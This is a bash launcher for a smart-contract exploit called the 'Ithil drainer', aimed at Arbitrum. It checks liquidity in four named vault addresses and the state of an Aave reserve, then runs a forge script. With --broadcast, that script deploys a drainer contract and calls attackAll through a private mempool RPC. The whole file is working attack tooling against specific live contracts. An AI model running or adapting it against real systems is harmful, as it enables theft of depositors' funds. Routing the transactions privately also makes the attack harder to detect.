#!/usr/bin/env bash
# EX-130 Ithil drainer - guarded launcher.
# Default = DRY-RUN (forge simulation, no broadcast). Broadcast requires
# --broadcast AND CONFIRM_BROADCAST=YES AND PRIVATE_RPC_URL (private submission).
set -euo pipefail
cd "$(dirname "$0")"
MODE="dry-run"
if [[ "${1:-}" == "--broadcast" ]]; then MODE="broadcast"; shift || true; elif [[ "${1:-}" == "--dry-run" ]]; then shift || true; fi
if [[ "$MODE" == "broadcast" ]]; then
  [[ "${CONFIRM_BROADCAST:-}" == "YES" ]] || { echo "ABORT: live broadcast requires CONFIRM_BROADCAST=YES" >&2; exit 2; }
  [[ -n "${PRIVATE_RPC_URL:-}" ]] || { echo "ABORT: broadcast requires PRIVATE_RPC_URL (private mempool RPC)" >&2; exit 2; }
fi
[[ -n "${PRIVATE_KEY:-}" ]] || { echo "ABORT: PRIVATE_KEY env var required (never commit it)" >&2; exit 2; }
[[ -n "${RPC_URL:-}" ]] || { echo "ABORT: RPC_URL env var required" >&2; exit 2; }
RPC="$RPC_URL"; [[ "$MODE" == "broadcast" ]] && RPC="$PRIVATE_RPC_URL"
CHAIN_ID="$(cast chain-id --rpc-url "$RPC")"
[[ "$CHAIN_ID" == "42161" ]] || { echo "ABORT: RPC chain id $CHAIN_ID != 42161" >&2; exit 2; }
# Preflight reads (no key printed)
for pair in "V1_USDT:0x8b002cf7380403329627149aA3D730E633BF1D33" "V2_USDT:0xc8d237311E9D7178b9DcadCE2F154053536B25C1" "V2_WETH:0x695f4c97D3fa483654340eFFE257bfe9855efE34" "V2_WBTC:0x597f2B7604e2B1CF001f2BCD882F75d53B1ea586"; do
  name="${pair%%:*}"; vault="${pair#*:}"
  fl="$(cast call "$vault" 'freeLiquidity()(uint256)' --rpc-url "$RPC" | awk '{print $1}')"
  echo "Preflight: $name freeLiquidity=$fl"
done
RES="$(cast call 0x243Aa95cAC2a25651eda86e80bEe66114413c43b 'getReserveConfigurationData(address)(uint256,uint256,uint256,uint256,uint256,bool,bool,bool,bool,bool)' 0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9 --rpc-url "$RPC" | tail -4 | tr '\n' ' ')"
echo "Preflight: Aave USDT reserve flags (usageCollat,borrow,stable,active,frozen)=$RES"
if [[ "$MODE" == "broadcast" ]]; then
  echo "LIVE BROADCAST MODE: deploying IthilDrainer and calling attackAll via private RPC."
  forge script BroadcastIthil.s.sol:BroadcastIthil --rpc-url "$PRIVATE_RPC_URL" --broadcast -vvvv
else
  echo "DRY-RUN MODE: simulating on RPC_URL; no transaction broadcast."
  forge script BroadcastIthil.s.sol:BroadcastIthil --rpc-url "$RPC_URL" -vvvv
fi
